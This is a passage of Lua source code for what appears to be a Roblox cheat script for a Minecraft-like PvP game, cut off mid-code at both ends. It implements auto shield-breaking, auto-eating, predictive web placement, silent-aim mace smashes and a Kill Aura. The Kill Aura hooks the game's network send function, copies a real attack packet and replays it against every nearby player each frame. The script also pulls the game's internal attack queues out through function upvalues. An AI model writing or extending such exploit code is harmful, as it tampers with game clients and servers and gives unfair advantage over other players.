local attacks = rawget(u116_queue, "attacks")
if type(attacks) ~= "number" or (pos - eye).Magnitude > K.SHIELD_REACH + 0.3 then
finishShield(job)
return
end
shieldLook(eye, pos)
u116_queue.attacks = attacks + 1
job.attacked = true
job.doneAt = tick + 1
else
shieldLook(eye, pos)
if tick >= job.doneAt then finishShield(job) end
end
return
end

if not K.shieldOn or not state or not isAlive() or not u116_queue then return end
if xbowJob or gapJob or clutchJob or webJob or maceJob or pearlJob or K.sideJob() then return end
if os.clock() < K.shieldCooldownUntil then return end
local eye = Controller.eye()
if not eye then return end
local target = K.pickShieldTarget(eye)
if not target then return end
local axeSlot = (findHotbarSlot(isAxeStack))
if not axeSlot then
if os.clock() - K.shieldLastWarn > 3 then
K.shieldLastWarn = os.clock()
notify("Auto Shield Break", "Put an axe in your hotbar!")
end
return
end
local attacks = rawget(u116_queue, "attacks")
if type(attacks) ~= "number" then
K.shieldOn = false
notify("Auto Shield Break", "Attack queue format not supported")
return
end
K.shieldTried[target] = os.clock()
if Hands.using then pcall(Hands.stopUsing, false) end
local newJob = {target = target, prevSlot = Hands.inv.selected, attacked = false, attackAt = tick}
shieldJob = newJob
if Hands.inv.selected ~= axeSlot then
u116_queue.select = axeSlot
-- [SHIELD] instant: the swap and the swing go out on the same tick instead of the swing waiting one tick
if not K.SHIELD_INSTANT then
newJob.attackAt = tick + 1
return
end
end
local pos = charPos(target.Character)
if pos then shieldLook(eye, pos) end
u116_queue.attacks = attacks + 1
newJob.attacked = true
newJob.doneAt = tick + 1
end

table.insert(Controller.beforeTick, 1, K.guard("Auto Shield Break", onShieldTick))
Log("INFO", "feature registered: Auto Shield Break")


K.GAP_COOLDOWN = 4
K.gapCooldownUntil = 0
K.gapLastWarn = 0

local function isGapStack(stack)
if type(stack) ~= "table" then return false end
local id = stack.id
return type(id) == "string" and id:find("golden_apple", 1, true) ~= nil and id:find("enchanted", 1, true) == nil
end

local function ownUsing()
local char = LP.Character
local using = char and char:GetAttribute("Using")
return type(using) == "string" and using ~= ""
end

local function ownHealth()
local char = LP.Character
if not char then return nil end
local health = char:GetAttribute("Health")
if type(health) ~= "number" then
local hum = char:FindFirstChildOfClass("Humanoid")
health = hum and hum.Health
end
return type(health) == "number" and health or nil
end

local function finishGap(job)
Input.setVirtual("use", false)
if Hands.using then pcall(Hands.stopUsing, false) end
if u116_queue and job.prevSlot and Hands.inv.selected ~= job.prevSlot then u116_queue.select = job.prevSlot end
gapJob = nil
K.gapCooldownUntil = os.clock() + K.GAP_COOLDOWN
end

local function onGapTick(state)
local job = gapJob
if not job then return end
if not state or not isAlive() or not u116_queue then
finishGap(job)
return
end
local tick = Controller.tickCount
if job.phase == 1 then
if Hands.using then pcall(Hands.stopUsing, false) end
if Hands.inv.selected ~= job.slot then u116_queue.select = job.slot end
job.phase = 2
job.nextTick = tick + 2
elseif job.phase == 2 then
if tick < job.nextTick then return end
local held = hotbarAt(job.slot)
if not isGapStack(held) then
finishGap(job)
return
end
job.startCount = held.count or held.c or 1
job.useStart = tick
job.phase = 3
Input.setVirtual("use", true)
else
local held = hotbarAt(job.slot)
local count = (isGapStack(held) and (held.count or held.c or 1)) or 0
local using = ownUsing()
if using then job.sawUsing = true end
local eaten = count < job.startCount
local released = job.sawUsing and not using
if eaten or released or tick - job.useStart > 70 then
finishGap(job)
return
end
Input.setVirtual("use", true)
end
end

table.insert(Controller.beforeTick, 1, K.guard("Auto Gaps", onGapTick))
Log("INFO", "feature registered: Auto Gaps")

do
local gapClock = 0
track(RunService.Heartbeat:Connect(function(dt)
gapClock = gapClock + dt
if gapClock < 0.1 then return end
gapClock = 0
if not K.gapOn or gapJob or xbowJob or shieldJob or clutchJob or webJob or maceJob or pearlJob or K.sideJob() or not isAlive() then return end
if os.clock() < K.gapCooldownUntil then return end
local health = ownHealth()
if not health or health <= 0 or health / 2 > K.gapHearts then return end
if ownUsing() or Hands.using ~= nil then return end
if not (u116_queue or bindHandsQueues()) then return end
local slot = (findHotbarSlot(isGapStack))
if not slot then
if os.clock() - K.gapLastWarn > 5 then
K.gapLastWarn = os.clock()
notify("Auto Gaps", "Put golden apples in your hotbar!")
end
return
end
gapJob = {slot = slot, prevSlot = Hands.inv.selected, phase = 1, nextTick = Controller.tickCount}
end))
end


K.webPriority = "Closest to crosshair"
K.WEB_RANGE = 5
K.WEB_REACH = 4.5
K.WEB_MAX_LEAD = 4
K.webPredict = 1
K.webHist = {}

local function isWebStack(stack)
local id = type(stack) == "table" and stack.id
return type(id) == "string" and id:find("web", 1, true) ~= nil
end

local WEB_DIRS = {Vector3.new(1, 0, 0), Vector3.new(-1, 0, 0), Vector3.new(0, 0, 1), Vector3.new(0, 0, -1)}
local FACE_OFFSETS = {{0, 0}, {0.25, 0}, {-0.25, 0}, {0, 0.25}, {0, -0.25}, {0.25, 0.25}, {-0.25, 0.25}, {0.25, -0.25}, {-0.25, -0.25}, {0.4, 0}, {-0.4, 0}, {0, 0.4}, {0, -0.4}}


local function facePoint(eye, cell, normal)
local t1, t2
if math.abs(normal.Y) > 0.5 then
t1, t2 = Vector3.new(1, 0, 0), Vector3.new(0, 0, 1)
elseif math.abs(normal.X) > 0.5 then
t1, t2 = Vector3.new(0, 1, 0), Vector3.new(0, 0, 1)
else
t1, t2 = Vector3.new(1, 0, 0), Vector3.new(0, 1, 0)
end
local base = cell + Vector3.new(0.5, 0.5, 0.5) + normal * 0.5
local best, bestDist = nil, math.huge
for _, o in ipairs(FACE_OFFSETS) do
local point = base + t1 * o[1] + t2 * o[2]
local delta = point - eye
local dist = delta.Magnitude
if dist > 1e-4 and dist < bestDist then
local hit = World.blockRay(eye, delta.Unit, dist + 0.6, {"Solid"})
if hit and hit.cell == cell and hit.normal and hit.normal:Dot(normal) > 0.9 then
best, bestDist = point, dist
end
end
end
return best, bestDist
end



local function sampleNear(samples, t)
local best, bestGap = nil, math.huge
for _, sm in ipairs(samples) do
local gap = math.abs(sm.t - t)
if gap < bestGap then best, bestGap = sm, gap end
end
return best
end

track(RunService.Heartbeat:Connect(function()
if not K.carts.web or not K.carts.web.on or not BLOCK then return end
local now = os.clock()
for _, plr in ipairs(Players:GetPlayers()) do
local char = plr ~= LP and plr.Character
local hrp = char and char:FindFirstChild("HumanoidRootPart")
if hrp then
local h = K.webHist[plr]
if not h then
h = {samples = {}, vel = Vector3.new(), knockedUntil = 0}
K.webHist[plr] = h
end
local list = h.samples
list[#list + 1] = {t = now, pos = hrp.Position / BLOCK}
while #list > 2 and now - list[1].t > 0.5 do table.remove(list, 1) end
local a = sampleNear(list, now - 0.12)
if a and now - a.t >= 0.06 then
local v1 = (list[#list].pos - a.pos) / (now - a.t)
local b = sampleNear(list, now - 0.24)
if b and a.t - b.t >= 0.06 then
local v0 = (a.pos - b.pos) / (a.t - b.t)
local dx, dz = v1.X - v0.X, v1.Z - v0.Z
if math.sqrt(dx * dx + dz * dz) > 6.5 then h.knockedUntil = now + 0.7 end
end
h.vel = v1
end
end
end
end))


function K.pingSeconds()
local ms
pcall(function() ms = game:GetService("Stats").Network.ServerStatsItem["Data Ping"]:GetValue() end)
if type(ms) == "number" and ms > 0 then return ms / 1000 end
local oneWay
pcall(function() oneWay = LP:GetNetworkPing() end)
if type(oneWay) == "number" and oneWay > 0 then return oneWay * 2 end
return 0.12
end



function K.webLeadSeconds()
return math.clamp((K.pingSeconds() + 0.27) * K.webPredict, 0.15, 1.2)
end




local function simulateTarget(feet0, vel0, knocked, steps)
local feet = feet0
local vx, vy, vz = vel0.X / 20, vel0.Y / 20, vel0.Z / 20
local speed = math.sqrt(vx * vx + vz * vz)
local dx, dz = 0, 0
if speed > 1e-3 then dx, dz = vx / speed, vz / speed end
local input = (not knocked) and speed >= 0.1
local accel = speed >= 0.2 and 0.026 or 0.02
local down = Vector3.new(0, -1, 0)
local floor = World.blockRay(feet + Vector3.new(0, 0.3, 0), down, 8, {"Solid"})
local grounded = floor ~= nil and (feet.Y - floor.pos.Y) <= 0.25 and vy < 0.1
if grounded then vy = 0 end
local path, landTick, landPos = {[0] = feet}, nil, nil
for k = 1, steps do
if grounded then
if not input then vx, vz = vx * 0.546, vz * 0.546 end
vy = 0
else
vx, vz = vx * 0.91, vz * 0.91
if input then vx, vz = vx + dx * accel, vz + dz * accel end
end
local hLen = math.sqrt(vx * vx + vz * vz)
if hLen > 1e-4 then
local dir = Vector3.new(vx / hLen, 0, vz / hLen)
local hit = World.blockRay(feet + Vector3.new(0, 0.9, 0), dir, hLen + 0.3, {"Solid"})
if hit then
feet = feet + dir * math.max(0, hit.dist - 0.3)
vx, vz, input = 0, 0, false
else
feet = feet + Vector3.new(vx, 0, vz)
end
end
if grounded then
local f = World.blockRay(feet + Vector3.new(0, 0.3, 0), down, 0.8, {"Solid"})
if f then feet = Vector3.new(feet.X, f.pos.Y, feet.Z) else grounded = false end
end
if not grounded then
if vy < 0 then
local hit = World.blockRay(feet + Vector3.new(0, 0.05, 0), down, -vy + 0.05, {"Solid"})
if hit then
feet = Vector3.new(feet.X, hit.pos.Y, feet.Z)
grounded, vy = true, 0
if not landTick then landTick, landPos = k, feet end
else
feet = feet + Vector3.new(0, vy, 0)
end
else
feet = feet + Vector3.new(0, vy, 0)
end
if not grounded then vy = (vy - 0.08) * 0.98 end
end
path[k] = feet
end
return path, landTick, landPos
end

local HEAD_DIRS = {Vector3.new(1, 0, 0), Vector3.new(-1, 0, 0), Vector3.new(0, 0, 1), Vector3.new(0, 0, -1), Vector3.new(0, 1, 0)}



local function headWebPlan(eye, headPt)
local cell = Vector3.new(math.floor(headPt.X), math.floor(headPt.Y), math.floor(headPt.Z))
local center = cell + Vector3.new(0.5, 0.5, 0.5)
local near, best, bestDist = false, nil, math.huge
for _, dir in ipairs(HEAD_DIRS) do
local hit = World.blockRay(center, dir, 0.6, {"Solid"})
if hit and hit.cell == cell + dir then
near = true
local point, dist = facePoint(eye, hit.cell, -dir)
if point and dist <= K.WEB_REACH and dist < bestDist then best, bestDist = point, dist end
end
end
return best and {point = best, kind = "wall"} or nil, near
end




local function planWeb(eye, plr)
local char = plr.Character
local hum = char and char:FindFirstChildOfClass("Humanoid")
if not hum or hum.Health <= 0 or char:GetAttribute("Alive") == false then return nil, "gone" end
local pos = charPos(char)
if not pos or (pos - eye).Magnitude > K.WEB_RANGE then return nil, "far" end
local rootDrop = ((Config and Config.ROOT_OFFSET) or 3.1) / BLOCK
local okH, height = pcall(World.height, char)
if not okH or type(height) ~= "number" then height = 1.8 end

local h = K.webHist[plr]
local vel = h and h.vel or Vector3.new()
local knocked = h ~= nil and os.clock() < h.knockedUntil
local feet0 = Vector3.new(pos.X, pos.Y - rootDrop, pos.Z)
local down = Vector3.new(0, -1, 0)
local floor0 = World.blockRay(feet0 + Vector3.new(0, 0.3, 0), down, 8, {"Solid"})
local above = floor0 and (feet0.Y - floor0.pos.Y) or math.huge

local ticks = math.floor(K.webLeadSeconds() * 20 + 0.5)
local path, landTick, landPos = simulateTarget(feet0, vel, knocked, math.max(ticks + 4, 40))
local final
if landTick and landTick > ticks then
final = landPos
else
final = path[math.min(ticks + 2, #path)]
end

local function wallAt(feet)
return headWebPlan(eye, Vector3.new(feet.X, feet.Y + height - 0.3, feet.Z))
end
local plan, near = wallAt(final)
if plan then return plan end
if not near and math.sqrt(vel.X * vel.X + vel.Z * vel.Z) < 1 then
plan, near = wallAt(feet0)
if plan then return plan end
end
if near then return nil, "wall" end

if above > 3 then return nil, "high" end
local floor = World.blockRay(Vector3.new(final.X, final.Y + 0.5, final.Z), down, 4, {"Solid"})
if not floor then return nil, "nofloor" end
local point, dist = facePoint(eye, floor.cell, Vector3.new(0, 1, 0))
if not point then return nil, "unseen" end
if dist > K.WEB_REACH then return nil, "reach" end
return {point = point, kind = "feet"}
end

local function pickWebTarget(eye)
local look = Controller.look()
local best, bestScore = nil, math.huge
K.webReason = nil
for _, plr in ipairs(Players:GetPlayers()) do
local pos = plr ~= LP and not K.isOwnerPlayer(plr) and charPos(plr.Character)
if pos then
local delta = pos - eye
if delta.Magnitude <= K.WEB_RANGE and delta.Magnitude > 1e-3 then
local plan, why = planWeb(eye, plr)
if plan then
local score
if K.webPriority == "Nearest person" then
score = delta.Magnitude
else
score = math.acos(math.clamp(look:Dot(delta.Unit), -1, 1))
end
if score < bestScore then best, bestScore = plr, score end
else
K.webReason = K.webReason or why
end
end
end
end
return best
end

local function webLook(eye, point)
local delta = point - eye
if delta.Magnitude > 1e-4 then
local unit = delta.Unit
silentLook(math.atan2(-unit.X, -unit.Z), math.asin(math.clamp(unit.Y, -0.999, 0.999)))
end
end

local function finishWeb(job)
if u116_queue and job.prevSlot and Hands.inv.selected ~= job.prevSlot then u116_queue.select = job.prevSlot end
webJob = nil
end

local function onWebTick(state)
local job = webJob
if not job then return end
if not state or not isAlive() or not u116_queue then
finishWeb(job)
return
end
local tick = Controller.tickCount
if job.phase == 1 then
if Hands.using then pcall(Hands.stopUsing, false) end
if Hands.inv.selected ~= job.slot then
u116_queue.select = job.slot
job.nextTick = tick + 1
else
job.nextTick = tick
end
job.phase = 2
end
if job.phase == 2 then
if tick < job.nextTick then return end
local eye = Controller.eye()
local plan = eye and planWeb(eye, job.target)
if not plan then
notify("Auto Web", "Target moved out of reach")
finishWeb(job)
return
end
job.point = plan.point
webLook(eye, plan.point)
u116_queue.uses = (u116_queue.uses or 0) + 1
job.phase = 3
job.nextTick = tick + 1
elseif job.phase == 3 then
local eye = Controller.eye()
if eye and job.point then webLook(eye, job.point) end
if tick < job.nextTick then return end
finishWeb(job)
end
end

table.insert(Controller.beforeTick, 1, K.guard("Auto Web", onWebTick))
Log("INFO", "feature registered: Auto Web")

local function startAutoWeb()
if xbowJob or shieldJob or gapJob or clutchJob or webJob or maceJob or pearlJob or K.sideJob() or not isAlive() then return end
if not queueReady("Auto Web") then return end
local eye = Controller.eye()
if not Controller.state or not eye then return end
local slot = (findHotbarSlot(isWebStack))
if not slot then
notify("Auto Web", "Put webs in your hotbar!")
return
end
local target = pickWebTarget(eye)
if not target then
local reasons = {
wall = "Can't reach the wall next to them!",
high = "They are too high in the air!",
reach = "Their web spot is out of reach!",
unseen = "No clear view of their web spot!",
nofloor = "There is no floor where they will be!",
}
notify("Auto Web", reasons[K.webReason] or ("No player within " .. K.WEB_RANGE .. " blocks!"))
return
end
webJob = {target = target, slot = slot, prevSlot = Hands.inv.selected, phase = 1, nextTick = Controller.tickCount}
end

do





K.MACE_REACH = 4.9
K.lastSmashTick = -100
K.lastArmorSwapTick = -100
K.pendingRestore = nil
K.slam = nil
K.slamPrev = nil
K.stunLock = {}

local Shared = ReplicatedStorage:WaitForChild("GameShared")
local Combat = nil
pcall(function() Combat = require(Shared.Systems.Combat) end)
K.maceMinFall = (Combat and tonumber(Combat.SMASH_MIN_FALL)) or 1.5


local u224_targets = nil
local lastTargetBind = -100

local function looksLikeTargetQueue(t)
return type(t) == "table" and rawget(t, "inv") == nil
and rawget(t, "attacks") == nil and rawget(t, "select") == nil
end

local function bindTargetQueue()
lastTargetBind = os.clock()
for _, btFn in ipairs(Controller.beforeTick) do
if type(btFn) == "function" and not (K.ourTicks and K.ourTicks[btFn]) and isQueue(upv(btFn, 1)) then
local pool = {}
for idx = 1, 12 do
local f = upv(btFn, idx)
if type(f) == "function" then table.insert(pool, f) end
end
for _, f in ipairs(pool) do
if fnName(f) == "attack" then
local t = upv(f, 1)
if looksLikeTargetQueue(t) then
u224_targets = t
return true
end
end
end
for _, f in ipairs(pool) do
local t = upv(f, 1)
if looksLikeTargetQueue(t) then
u224_targets = t
return true
end
end
end
end
return false
end

bindTargetQueue()
Log("INFO", "attack target list: " .. (u224_targets and "found" or "NOT FOUND, smashes use the game's own aim pick"))

local function forceTarget(target)
if not u224_targets and os.clock() - lastTargetBind > 1 then bindTargetQueue() end
if u224_targets then
table.clear(u224_targets)
table.insert(u224_targets, {look = Controller.look(), target = target})
end
end


local function findAnySlot(predicate)
for i = 1, 9 do
local item = hotbarAt(i)
if item and predicate(item) then return i, item, "hotbar" end
end
local inventory = Hands.inv and Hands.inv.inventory
if type(inventory) == "table" then
for k, item in pairs(inventory) do
if type(k) == "number" and item and predicate(item) then return k + 10, item, "inventory" end
end
end
return nil, nil, nil
end

local function defOf(item)
local ok, def = pcall(Items.def, item)
return ok and def or nil
end

local function getShieldBreakSlot()
return (findHotbarSlot(function(it)
local def = defOf(it)
return def and def.disablesShield == true
end))
end

local function maceEnch(item, name)
local ench = type(item.ench) == "table" and item.ench or nil
return ench and tonumber(ench[name]) or 0
end


local function getBestMaceSlot(fallDist)
if not K.maceSwitch and not K.elyTarget and not K.tmTarget then
local held = hotbarAt(Hands.inv.selected)
if type(held) == "table" and held.id == "mace" then return Hands.inv.selected end
return nil
end
local densitySlot, breachSlot, anySlot = nil, nil, nil
for i = 1, 9 do
local item = hotbarAt(i)
if type(item) == "table" and item.id == "mace" then
anySlot = anySlot or i
if maceEnch(item, "density") > 0 or maceEnch(item, "wind_burst") > 0 then densitySlot = densitySlot or i end
if maceEnch(item, "breach") > 0 then breachSlot = breachSlot or i end
end
end
if K.macePriority == "Density" then return densitySlot or breachSlot or anySlot end
if K.macePriority == "Breach" then return breachSlot or densitySlot or anySlot end
if fallDist > 5.5 and densitySlot then return densitySlot end
if breachSlot and fallDist <= 5.5 then return breachSlot end
return densitySlot or breachSlot or anySlot
end


local function swapChestArmor(wantElytra, hotbarOnly)
if not isAlive() or Controller.tickCount - K.lastArmorSwapTick < 5 then return false end
local armor = Hands.inv.armor
local chest = armor and armor.chest
local wearingElytra = chest ~= nil and chest.id == "elytra"
if wantElytra ~= nil and wearingElytra == wantElytra then return false end
local function chestMatch(it)
local def = defOf(it)
if wantElytra == true then return it.id == "elytra" end
if wantElytra == false then return def and def.kind == "armor" and def.slot == "chest" end
return it.id == "elytra" or (def and def.kind == "armor" and def.slot == "chest")
end
local slot, where
if hotbarOnly then
-- [PERF] the full inventory used to be scanned and then thrown away when the match was not in the hotbar
for hotbarIndex = 1, 9 do
local item = hotbarAt(hotbarIndex)
if item and chestMatch(item) then
slot, where = hotbarIndex, "hotbar"
break
end
end
else
local _
slot, _, where = findAnySlot(chestMatch)
end
if not slot then return false end
if hotbarOnly and where ~= "hotbar" then return false end
K.lastArmorSwapTick = Controller.tickCount
if where == "hotbar" and u116_queue then
local previous = Hands.inv.selected
if previous ~= slot then
u116_queue.select = slot
K.pendingRestore = {slot = previous, tick = Controller.tickCount + 1}
end
u116_queue.uses = (u116_queue.uses or 0) + 1
return true
end
Net.send({a = "inv", op = "open"})
Net.send({a = "inv", op = "click", slot = slot, shift = false, right = false})
Net.send({a = "inv", op = "click", slot = 102, shift = false, right = false})
Net.send({a = "inv", op = "click", slot = slot, shift = false, right = false})
Net.send({a = "inv", op = "close"})
return true
end


local function getBestAimPointAndAngles(eyePos, target)
local width = target.width or Config.WIDTH
local height = target.height or Config.HEIGHT
local halfW = (width * 0.5) * 0.80
local minB = Vector3.new(target.feet.X - halfW, target.feet.Y + 0.08, target.feet.Z - halfW)
local maxB = Vector3.new(target.feet.X + halfW, target.feet.Y + height - 0.08, target.feet.Z + halfW)
local closest = Vector3.new(
math.clamp(eyePos.X, minB.X, maxB.X),
math.clamp(eyePos.Y, minB.Y, maxB.Y),
math.clamp(eyePos.Z, minB.Z, maxB.Z)
)
local center = target.feet + Vector3.new(0, height * 0.5, 0)
local aimPoint = closest:Lerp(center, 0.25)
local delta = aimPoint - eyePos
if delta.Magnitude < 1e-5 then return Controller.look(), Controller.yaw, Controller.pitch end
local unit = delta.Unit
return unit, math.atan2(-unit.X, -unit.Z), math.asin(math.clamp(unit.Y, -0.999, 0.999))
end


local function getClosestTarget(maxReach, fovDeg, ignoreWalls)
local eye = Controller.eye()
if not eye then return nil end
local myLook = Controller.look()
local cosHalf = math.cos(math.rad((fovDeg or 360) * 0.5))
local best, bestDist = nil, maxReach
for _, t in ipairs(World.targets()) do
local aimDir = getBestAimPointAndAngles(eye, t)
if not K.isOwnerModel(t.model) and ((fovDeg or 360) >= 359 or myLook:Dot(aimDir) >= cosHalf) then
local hitDist = World.rayBox(eye, aimDir, t.feet, t.height, 0, t.width)
if hitDist and hitDist <= bestDist then
local wall = not ignoreWalls and World.blockRay(eye, aimDir, hitDist, {"Solid"})
if not wall or wall.dist >= hitDist then best, bestDist = t, hitDist end
end
end
end
return best
end

-- ===== Kill Aura (Combat tab > Kill Aura) =====
-- Targets: everyone inside the range (nearest first, walls skipped), all of them on every click.
-- Fast mode: a genuine attack packet of yours is copied once, then one copy per target and click goes out every frame
-- with the target swapped. Nothing touches your yaw, so you walk wherever you want.
-- Queue mode (until a packet is copied, or with Fast Mode off): the attacks go through the game's own attack queue,
-- aimed by the queue entry and not by turning you, so movement is not pulled toward the targets either.
do
local KA = K.ka

-- remembers the last genuine attack packet; our own copies are ignored through KA.sending
do
local prev = Net.send
if type(prev) == "function" then
local function tap(message, ...)
if KA.tapOn and not KA.sending and type(message) == "table" and message.a == "attack" then
local copy = {}
for k, v in pairs(message) do copy[k] = v end
KA.template = copy
KA.templateSlot = Hands.inv and Hands.inv.selected
end
return prev(message, ...)
end
if pcall(function() Net.send = tap end) then
KA.tapOn = true
function K.kaNetRestore()
KA.tapOn = false
if Net.send == tap then pcall(function() Net.send = prev end) end
end
else
Log("WARN", "kill aura: attacks cannot be copied, queue mode only")
end
end
end

function K.kaDirectReady()
return K.killAuraDirect == true and KA.template ~= nil and KA.templateSlot == Hands.inv.selected
end

local function kaDistance(eye, t)
local feet = t.feet
local half = t.width * 0.5
local cx = math.clamp(eye.X, feet.X - half, feet.X + half)
local cy = math.clamp(eye.Y, feet.Y, feet.Y + t.height)
local cz = math.clamp(eye.Z, feet.Z - half, feet.Z + half)
return (Vector3.new(cx, cy, cz) - eye).Magnitude
end

local function kaCandidates(eye)
local list = {}
local range = K.killAuraRange
for _, t in ipairs(World.targets()) do
local model = t.model
if model and typeof(t.feet) == "Vector3" and type(t.height) == "number" and type(t.width) == "number" then
local dist = kaDistance(eye, t)
if dist <= range and model ~= LP.Character and not K.isOwnerModel(model) then
local hp = model:GetAttribute("Health")
local alive = model:GetAttribute("Alive") ~= false and model:GetAttribute("Gamemode") ~= "spectator"
if alive and not (type(hp) == "number" and hp <= 0) and not (K.shieldOn and K.isShielding(model)) then
local id = model:GetAttribute("EntityId")
if id == nil then id = t.id end
if id ~= nil then table.insert(list, {t = t, d = dist, id = id}) end
end
end
end
end
table.sort(list, function(a, b)
if a.d ~= b.d then return a.d < b.d end
return tostring(a.id) < tostring(b.id)
end)
local out = {}
for _, e in ipairs(list) do
if #out >= K.KA_MAX_TARGETS then break end
local aimDir, yaw, pitch = getBestAimPointAndAngles(eye, e.t)
local wall = World.blockRay(eye, aimDir, math.max(e.d, 0.05), {"Solid"})
if not (wall and wall.dist < e.d - 0.05) then
e.dir, e.yaw, e.pitch = aimDir, yaw, pitch
table.insert(out, e)
end
end
return out
end

local function kaBusy(state)
return not state or not isAlive() or not u116_queue
or xbowJob or shieldJob or gapJob or clutchJob or webJob or maceJob or pearlJob
or K.sideJob() or K.elyTarget or Hands.using
end

-- queue mode, once per game tick
local function onKillAuraTick(state)
local now = os.clock()
local dt = math.clamp(now - KA.last, 0, 0.25)
KA.last = now
if not K.killAuraOn or K.kaDirectReady() then
KA.acc = 0
return
end
local cps = K.killAuraCps
KA.acc = math.min(KA.acc + cps * dt, cps * 0.15 + 1)
if kaBusy(state) then
KA.acc = math.min(KA.acc, 1)
return
end
local n = math.min(math.floor(KA.acc), K.KA_MAX_PER_TICK)
if n < 1 then return end
local queued = rawget(u116_queue, "attacks")
if type(queued) ~= "number" then
if not KA.warned then
KA.warned = true
notify("Kill Aura", "Attack queue format not supported")
end
return
end
-- the game has not used the last attacks yet, or another module has an action queued: wait, the budget carries over
if queued > 0 or u116_queue.select or (tonumber(u116_queue.swaps) or 0) > 0 or (tonumber(u116_queue.uses) or 0) > 0 then return end
local eye = Controller.eye()
if not eye then return end
local list = kaCandidates(eye)
if #list == 0 then
KA.acc = math.min(KA.acc, 1)
return
end
n = math.min(n, math.max(1, math.floor(24 / #list)))
if not u224_targets and os.clock() - lastTargetBind > 1 then bindTargetQueue() end
if u224_targets then
table.clear(u224_targets)
for _ = 1, n do
for _, e in ipairs(list) do
table.insert(u224_targets, {look = e.dir, target = e.t})
end
end
u116_queue.attacks = n * #list
else
-- no attack target list found: the only way left to aim the swing is to look at the nearest one for this tick
silentLook(list[1].yaw, list[1].pitch)
u116_queue.attacks = n
end
KA.acc = KA.acc - n
end

-- fast mode, once per frame
local function onKillAuraFrame(dt)
if not K.killAuraOn or not K.kaDirectReady() then
KA.dacc = 0
return
end
if kaBusy(Controller.state) then
KA.dacc = math.min(KA.dacc, 1)
return
end
local cps = K.killAuraCps
KA.dacc = math.min(KA.dacc + cps * math.clamp(tonumber(dt) or 0, 0, 0.1), math.max(2, cps * 0.05))
local clicks = math.floor(KA.dacc)
if clicks < 1 then return end
local now = os.clock()
if not KA.list or now - KA.listAt > 0.05 then
local eye = Controller.eye()
if not eye then return end
KA.list = kaCandidates(eye)
KA.listAt = now
end
local list = KA.list
if #list == 0 then
KA.dacc = math.min(KA.dacc, 1)
return
end
clicks = math.min(clicks, math.max(1, math.floor(K.KA_MAX_SENDS / #list)))
local template = KA.template
for _ = 1, clicks do
for _, e in ipairs(list) do
local message = {}
for k, v in pairs(template) do message[k] = v end
message.target = e.id
if typeof(message.look) == "Vector3" then message.look = e.dir end
KA.sending = true
pcall(Net.send, message)
KA.sending = false
end
end
KA.dacc = KA.dacc - clicks
end

table.insert(Controller.beforeTick, 1, K.guard("Kill Aura", onKillAuraTick))
track(RunService.Heartbeat:Connect(K.guard("Kill Aura Fast", onKillAuraFrame)))
Log("INFO", "feature registered: Kill Aura")
end

function K.finishMace(job)
maceJob = nil
local restore = K.pendingRestore
if restore and u116_queue then
if Hands.inv.selected ~= restore.slot then u116_queue.select = restore.slot end
K.pendingRestore = nil
end
end


local function stunSlamStart(target)
if not K.maceSwitch or not target or not target.model or not u116_queue then return false end
if target.model:GetAttribute("Using") ~= "shield" then return false end
if (K.stunLock[target.id] or 0) > Controller.tickCount then return false end
local axeSlot = getShieldBreakSlot()
local eye = Controller.eye()
if not axeSlot or not eye then return false end
local _, aimYaw, aimPitch = getBestAimPointAndAngles(eye, target)
K.slamPrev = Hands.inv.selected
if Hands.inv.selected ~= axeSlot then u116_queue.select = axeSlot end
silentLook(aimYaw, aimPitch)
u116_queue.attacks = 1
forceTarget(target)
K.stunLock[target.id] = Controller.tickCount + 40
K.slam = {at = os.clock() + 0.1, started = os.clock()}
maceJob = {untilTick = Controller.tickCount + 4}
return true
end

local function queueMaceSmash(target)
local state = Controller.state
local eye = Controller.eye()
if not state or not eye or not target or not u116_queue then return false end
if Controller.tickCount - K.lastSmashTick < 6 then return false end
local aimYaw, aimPitch
if K.maceSilent then
local _
_, aimYaw, aimPitch = getBestAimPointAndAngles(eye, target)
end
local maceSlot = getBestMaceSlot(tonumber(state.fallDistance) or 0)
if not maceSlot then return false end
local followUp = false
if K.slam then
if os.clock() < K.slam.at and os.clock() - K.slam.started < 1 then return false end
K.slam = nil
followUp = true
elseif stunSlamStart(target) then
return true
end
local origSlot = Hands.inv.selected
local returnSlot = followUp and K.slamPrev or origSlot
if maceSlot ~= origSlot then
u116_queue.select = maceSlot
if returnSlot and returnSlot ~= maceSlot then
K.pendingRestore = {slot = returnSlot, tick = Controller.tickCount + 1}
end
end
K.slamPrev = nil
if aimYaw then silentLook(aimYaw, aimPitch) end
u116_queue.attacks = 1
forceTarget(target)
K.lastSmashTick = Controller.tickCount
maceJob = {untilTick = Controller.tickCount + 3}
return true
end

local function onMaceTick(state)
local restore = K.pendingRestore
if restore and Controller.tickCount >= restore.tick and u116_queue then
if not u116_queue.select and Hands.inv.selected ~= restore.slot then u116_queue.select = restore.slot end
K.pendingRestore = nil
end
if maceJob and Controller.tickCount > maceJob.untilTick then maceJob = nil end
if K.slam and os.clock() - K.slam.started > 2 then
K.slam = nil
K.slamPrev = nil
end

if state and (state.onGround or state.inWater or state.vel.Y > 0.2) then K.maceUsed = false end
if K.tmTarget or K.spearTarget then return end

local chainOn = K.elyTarget ~= nil
if not (K.maceOn or chainOn) or not state or not isAlive() or not u116_queue then return end

if Hands.using then return end
if xbowJob or shieldJob or gapJob or clutchJob or webJob or pearlJob or K.sideJob() then return end

local fall = tonumber(state.fallDistance) or 0
if getBestMaceSlot(fall) == nil then return end

if K.maceElytraDive and state.gliding and fall > 2.0 then
if getClosestTarget(K.MACE_REACH + 2.5, 360) and swapChestArmor(false, true) then return end
end

if fall > K.maceMinFall and not state.gliding and (chainOn or not K.maceUsed) then
local target = getClosestTarget(K.MACE_REACH, 360)
if target and queueMaceSmash(target) and K.lastSmashTick == Controller.tickCount then
K.maceUsed = true
end
end
end

table.insert(Controller.beforeTick, 1, K.guard("Auto Mace", onMaceTick))
Log("INFO", "feature registered: Auto Mace")




local EL = {
height = 9,
maxRockets = 1,
swapRange = 16,
climbPitch = math.rad(60),
pickRange = 200,
pickCone = 20,
aimRocketsMax = 2,
lastJump = -100,
lastFirework = -100,
swapTick = nil,
rockets = 0,
mark = -1,
feet = nil,
trackTick = nil,
vel = Vector3.new(0, 0, 0),
phase = "launch",
flipTick = nil,
aimRockets = 0,
lastPhase = nil,
phaseTick = 0,
stuck = 0,
startTick = 0,
}
K.elyTarget = nil

local function findTargetById(id)
for _, t in ipairs(World.targets()) do
if t.id == id then return t end
end
return nil
end

local function pulseJump()
Input.setVirtual("jump", true)
task.delay(0.06, function() Input.setVirtual("jump", false) end)
end

local function getFireworkSlot()
return (findHotbarSlot(function(it)
